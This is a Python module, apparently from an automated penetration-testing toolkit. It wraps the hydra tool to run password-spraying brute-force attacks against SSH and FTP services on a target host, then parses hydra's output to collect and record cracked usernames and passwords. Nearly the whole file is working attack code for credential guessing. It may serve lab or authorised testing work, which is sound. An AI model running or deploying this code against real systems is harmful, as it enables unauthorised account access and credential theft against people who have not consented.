import re

from .logger import log
from .util import run
from . import state


def spray(target: str, port: int, service: str, userlist: str, passlist: str) -> list[tuple[str, str]]:
    """Run targeted hydra spray for supported services. Returns [(user,pass)]."""
    name = f"hydra_{service}_{port}"
    if port == 22 or service == "ssh":
        out = run(
            f"hydra -L {userlist} -P {passlist} -t 4 -f -o out/{name}.txt ssh://{target}",
            name, timeout=3600, ip=target, port=port, kind="creds", save=False,
        )
    elif port == 21 or service == "ftp":
        out = run(
            f"hydra -L {userlist} -P {passlist} -t 4 -f -o out/{name}.txt ftp://{target}",
            name, timeout=3600, ip=target, port=port, kind="creds",
        )
    else:
        log.info("no auto-spray rule for %s/%s (run hydra manually for web forms)", service, port)
        return []

    creds = parse_hydra(out)
    for u, p in creds:
        state.add_cred(target, port, service, u, source="hydra")
        log.info("CREDENTIAL FOUND for user %s (%s); secret kept in memory only", u, service)
    return creds


def parse_hydra(text: str) -> list[tuple[str, str]]:
    found: list[tuple[str, str]] = []
    for line in (text or "").splitlines():
        # [22][ssh] host: 10.10.10.10   login: bob   password: secret
        m = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", line)
        if m:
            found.append((m.group(1), m.group(2)))
    return found
